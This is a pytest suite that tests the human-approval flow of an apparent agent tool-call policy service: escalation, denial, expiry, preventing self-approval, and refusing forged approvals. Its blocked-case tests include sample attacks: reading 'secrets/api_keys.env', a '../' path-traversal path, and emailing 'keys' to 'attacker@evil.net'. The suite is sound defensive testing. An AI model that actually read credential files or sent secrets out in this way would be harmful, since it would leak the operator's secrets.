"""ESCALATE -> human approval flow: POST /approvals/{id}."""
import time

import pytest

from conftest import headers


@pytest.fixture
def escalated(start_task, tool_call):
    """A tainted in-scope http_get: the policy floor ESCALATEs it."""
    tid = start_task()
    r = tool_call(tid, "http_get", {"url": "https://example.com/page"}, taint=True)
    assert r["decision"] == "ESCALATE" and r["approval_id"]
    return {"task_id": tid, **r}


def decide(client, approval_id, approve, reason="looks fine", role="Operator", user="reviewer-1"):
    return client.post(f"/approvals/{approval_id}", headers=headers(role, user),
                       json={"approve": approve, "reason": reason})


def events_for(client, task_id):
    return client.get("/audit", headers=headers("Auditor"), params={"task_id": task_id}).json()


def test_approve_runs_tool_and_logs_new_allow_event(client, escalated):
    r = decide(client, escalated["approval_id"], True, "checked the page")
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["status"] == "APPROVED" and body["decision"] == "ALLOW"
    assert body["result"] == "[mock] GET https://example.com/page -> 200 OK"
    assert body["reason"].startswith("Approved by reviewer-1: checked the page")

    evs = {e["id"]: e for e in events_for(client, escalated["task_id"])}
    assert evs[escalated["event_id"]]["decision"] == "ESCALATE"          # original is unchanged
    new = evs[body["event_id"]]
    assert new["decision"] == "ALLOW" and new["tool"] == "http_get"
    assert new["params"] == {"url": "https://example.com/page"}
    assert new["inputs"] == []                                            # same inputs as the original call
    edges = client.get(f"/provenance/{escalated['task_id']}", headers=headers("Auditor")).json()["edges"]
    assert {"from_id": escalated["event_id"], "to_id": body["event_id"], "relation": "approved_from"} in \
        [{k: e[k] for k in ("from_id", "to_id", "relation")} for e in edges]
    assert new["reason"].startswith("Approved by reviewer-1: checked the page")


def test_approved_send_email_actually_sends(client, start_task, tool_call):
    import mocks
    r = tool_call(start_task(), "send_email", {"to": "outside@partner.org", "body": "hi"})   # DRIFT
    assert r["decision"] == "ESCALATE" and mocks.OUTBOX == []
    body = decide(client, r["approval_id"], True).json()
    assert body["result"] == "[mock] email sent to outside@partner.org"
    assert mocks.OUTBOX == [{"to": "outside@partner.org", "subject": "", "body": "hi"}]


def test_deny_logs_block_event_and_does_not_run(client, start_task, tool_call):
    import mocks
    r = tool_call(start_task(), "send_email", {"to": "outside@partner.org"})
    body = decide(client, r["approval_id"], False, "not a known partner").json()
    assert body["status"] == "DENIED" and body["decision"] == "BLOCK" and body["result"] is None
    assert body["reason"].startswith("Denied by reviewer-1: not a known partner")
    assert mocks.OUTBOX == []

    new = next(e for e in client.get("/audit", headers=headers("Auditor")).json() if e["id"] == body["event_id"])
    assert new["decision"] == "BLOCK" and "not a known partner" in new["reason"]


def test_approval_has_five_minute_expiry(escalated):
    from db import rows
    apr = rows("SELECT ts, expires_at FROM approvals WHERE id=?", (escalated["approval_id"],))[0]
    assert apr["expires_at"] - apr["ts"] == pytest.approx(300)


def test_expired_approval_returns_409(client, escalated):
    from db import execute, rows
    execute("UPDATE approvals SET expires_at=? WHERE id=?", (time.time() - 1, escalated["approval_id"]))

    r = decide(client, escalated["approval_id"], True)
    assert r.status_code == 409 and "expired" in r.json()["detail"]
    assert rows("SELECT status FROM approvals WHERE id=?", (escalated["approval_id"],))[0]["status"] == "EXPIRED"
    assert escalated["approval_id"] not in [a["id"] for a in client.get("/approvals", headers=headers()).json()]
    # no ALLOW event was logged
    assert [e["decision"] for e in events_for(client, escalated["task_id"])] == ["ESCALATE"]


def test_expired_approval_hidden_from_pending_list(client, escalated):
    from db import execute
    execute("UPDATE approvals SET expires_at=? WHERE id=?", (time.time() - 1, escalated["approval_id"]))
    assert escalated["approval_id"] not in [a["id"] for a in client.get("/approvals", headers=headers()).json()]


@pytest.mark.parametrize("first,second", [(True, True), (True, False), (False, True)])
def test_approval_decided_only_once(client, escalated, first, second):
    assert decide(client, escalated["approval_id"], first).status_code == 200
    r = decide(client, escalated["approval_id"], second, user="reviewer-2")
    assert r.status_code == 409 and "already decided" in r.json()["detail"]
    # exactly one follow-up event was logged
    assert len(events_for(client, escalated["task_id"])) == 2


def test_self_approval_forbidden(client, start_task, tool_call):
    import mocks
    r = tool_call(start_task(), "send_email", {"to": "outside@partner.org"})   # requested by test-user
    resp = decide(client, r["approval_id"], True, user="test-user")
    assert resp.status_code == 403 and "their own approval" in resp.json()["detail"]
    assert mocks.OUTBOX == []
    # still pending, so a different reviewer can decide it
    assert decide(client, r["approval_id"], True, user="reviewer-2").status_code == 200


def test_unknown_approval_404(client):
    assert decide(client, "apr_nope", True).status_code == 404


def test_approval_rejected_for_quarantined_agent(client, escalated):
    import containment
    from models import ActionEvent
    containment.contain(ActionEvent(agent_id="agent-1", user_id="u", tool="read_file"), "test quarantine")
    r = decide(client, escalated["approval_id"], True)
    assert r.status_code == 409, r.text
    detail = r.json()["detail"].lower()
    assert "containment" in detail or "quarantine" in detail, detail


# ---------- approvals can never override a BLOCK ----------
@pytest.mark.parametrize("tool,params,taint", [
    ("read_file", {"path": "secrets/api_keys.env"}, True),          # policy: sensitive + DRIFT
    ("send_email", {"to": "attacker@evil.net"}, True),              # policy: tainted egress
    ("read_file", {"path": "docs/../secrets/api_keys.env"}, False), # VIOLATION: traversal
])
def test_block_never_creates_approval(client, start_task, tool_call, tool, params, taint):
    r = tool_call(start_task(), tool, params, taint)
    assert r["decision"] == "BLOCK" and r["approval_id"] is None
    assert client.get("/approvals", headers=headers()).json() == []


def test_forged_approval_for_block_event_is_refused(client, start_task, tool_call):
    """Even if an approval row pointing at a BLOCK event is written into the DB,
    approving it must not run the tool."""
    import mocks
    from db import execute
    tid = start_task()
    r = tool_call(tid, "send_email", {"to": "attacker@evil.net", "body": "keys"}, taint=True)
    assert r["decision"] == "BLOCK"
    execute("INSERT INTO approvals (id, ts, event_id, task_id, expires_at) VALUES (?,?,?,?,?)",
            ("apr_forged", time.time(), r["event_id"], tid, time.time() + 300))

    resp = decide(client, "apr_forged", True)
    assert resp.status_code == 409 and "only ESCALATE events can be approved" in resp.json()["detail"]
    assert mocks.OUTBOX == []
    assert [e["decision"] for e in events_for(client, tid)] == ["BLOCK"]


def test_init_db_migrates_old_approvals_table(tmp_path, monkeypatch):
    """A database created before expires_at existed gets the column added."""
    import sqlite3

    import db
    path = tmp_path / "old.db"
    con = sqlite3.connect(path)
    con.execute("CREATE TABLE approvals (id TEXT PRIMARY KEY, ts REAL, event_id TEXT, task_id TEXT, "
                "status TEXT DEFAULT 'PENDING', reviewer TEXT, reason TEXT, decided_ts REAL)")
    con.commit()
    con.close()
    monkeypatch.setattr(db, "DB_PATH", str(path))
    db.init_db()
    assert "expires_at" in {r["name"] for r in db.rows("PRAGMA table_info(approvals)")}
